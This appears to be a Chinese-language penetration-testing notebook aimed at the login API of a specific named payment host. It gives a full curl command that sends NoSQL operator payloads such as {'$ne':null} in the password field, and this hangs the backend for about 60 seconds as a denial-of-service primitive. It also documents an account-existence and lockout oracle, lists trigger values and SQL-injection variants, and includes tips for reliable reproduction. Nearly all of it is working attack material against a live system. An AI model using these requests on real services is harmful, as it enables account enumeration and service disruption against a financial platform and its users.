目标: POST https://interac.express-connect.com/x-api/login
外层协议(fetchr): {"body":{"username":<v>,"password":<v>},"context":{},"operation":"create","params":{},"resource":"login"}
Content-Type: application/json + X-Requested-With: XMLHttpRequest；无需会话（匿名 operation=create）。
注：若在别处看到外层键写成 "resou…" 的变形，是文本替换事故，真实字段名是 resource。

【账号/锁定 oracle（既证）】
500/910B "Wrong username or password!" = 否定；
500/971B "Too many unsuccessful attempts, the account is locked..." = 账号存在且已锁。
Set-Cookie 只有 AWSALB* 与匿名 connect.sid，均不是成功判据。

【阳性：未认证 60s 挂起（DoS 原语，唯一可复现异常）】
前置：一个真实存在且未锁定的账号名（不存在时接口正常快速回错，必须先做存在性对照）。
请求：
  curl --noproxy '*' -sS -m 200 -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
    -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' -A "$ARTEX_UA" \
    --data-binary '{"body":{"username":"<EXISTING_ACCOUNT>","password":{"$ne":null}},"context":{},"operation":"create","params":{},"resource":"login"}' \
    https://interac.express-connect.com/x-api/login
回显：60.6s 后 HTTP/2 504、534B、server: awselb/2.0、<html>…<title>504 Gateway Time-out</title>…、无 connect.sid。
短超时（-m 15）时为 0 字节、curl rc=28 —— "连接已建立但服务端 0 字节"本身即挂起信号。
触发值集合（均为真值非字符串）：{"$ne":null}、{"$gt":""}、{"$regex":"^"}、{"$eq":"zzz-not-a-hash"}、{"$in":[...]}、{"$nin":[...]}、{"$exists":false}、{"$type":"string"}、{}、{"a":1}、["x"]、true、12345。
关键判别：{"$eq":"zzz-not-a-hash"} 不可能匹配任何哈希却同样挂起 ⇒ password 未作为查询谓词求值，而是进入应用内口令比较并抛出未捕获异常。

【必做对照（缺一不可）】
A 不存在账号：同 body username=zzz-nonexist-9182 → 500/910B "Wrong username or password!" 0.70s
B 假值短路：password=null / false / 0 → 500/910B 0.64-0.73s
C fetchr 层通用性：POST /x-api/ConfigurationService {"body":{},"context":{},"operation":"read","params":{"$ne":null},"resource":"ConfigurationService"} → 200/19190B，与 params={} 的响应逐字节同长；["x"]/null/0 同样 200 ⇒ fetchr 不通用拒绝非标量，login 挂起是资源级行为。

【失败/误判的常见原因】
1) 用了不存在的账号 → 快速 910B，误判"不触发"。
2) 用了假值（null/false/0/""）→ 被短路成普通错误。
3) 只跑 -m 15 看到 0 字节，误判为网络不通：必须 -m 200 等 504 并抓 server: awselb/2.0。
4) 网关阈值不同（非 60s）：判据是"同账号同 body 挂起、换账号立即快速回错"，不是死抠 60s 这个数字。
5) 用 Python urllib 请求该主机 → TLS 层被断（SSL EOF/timeout），改用 curl --noproxy '*'。
6) 反复用真实账号试 → 触发锁定（971B），后续判据失效，先换号或停手。

【阴性：SQL（12 变体）】
username = "' OR 1=1 --" / "' OR 1=1#" / "<ACCT>'--" / '<ACCT>"--' / "<ACCT>\u0000'--" / "`<ACCT>`" / "<ACCT>'; SELECT 1;--" / "<ACCT>'" / "'" / '<ACCT>\"' / "<ACCT>' AND '1'='1" → 全 500/910B/0.62-0.73s，无 SQL 错误文本。
password = "' OR '1'='1" / "x' OR 1=1 --" → 500/971B 锁定提示（账号命中后才做锁定检查）。

【阴性：username 侧操作符/类型】
username={"$ne":null}/null/false/0/12345/"\u0000" → 正常 910B；
["<ACCT>"] → 971B 锁定提示（数组被转字符串命中账号）；
{"$regex":"^J"}、{"$regex":"^Z"}（不匹配任何账号）、{"$exists":true} → 挂起；
"<ACCT> "（尾空格）仍命中账号（trim）；"<ACCT>\u0000" 不命中账号（null-byte 只截断锁定键）。

【阴性对照：其他 fetchr 资源】
ConfigurationService read params={"$ne":null}/["x"]/null/0 → 200/19190B 与正常读一致；
processPage params={"$ne":null} → 200/926B；ecsProcessors → 200/1418B。

【会话面】
无任何 200/data/303/session；匿名 connect.sid 打 /x-api/transaction read、/x-api/user read → 500/900 "Unauthorized User"。

【影响与边界】
未认证单请求即可占住一条后端连接约 60s，30+ 次稳定复现；并发能不能堆到拒绝服务未测（未做压力测试，不得在未授权/生产上压测）。本条不涉及会员数据或资金面。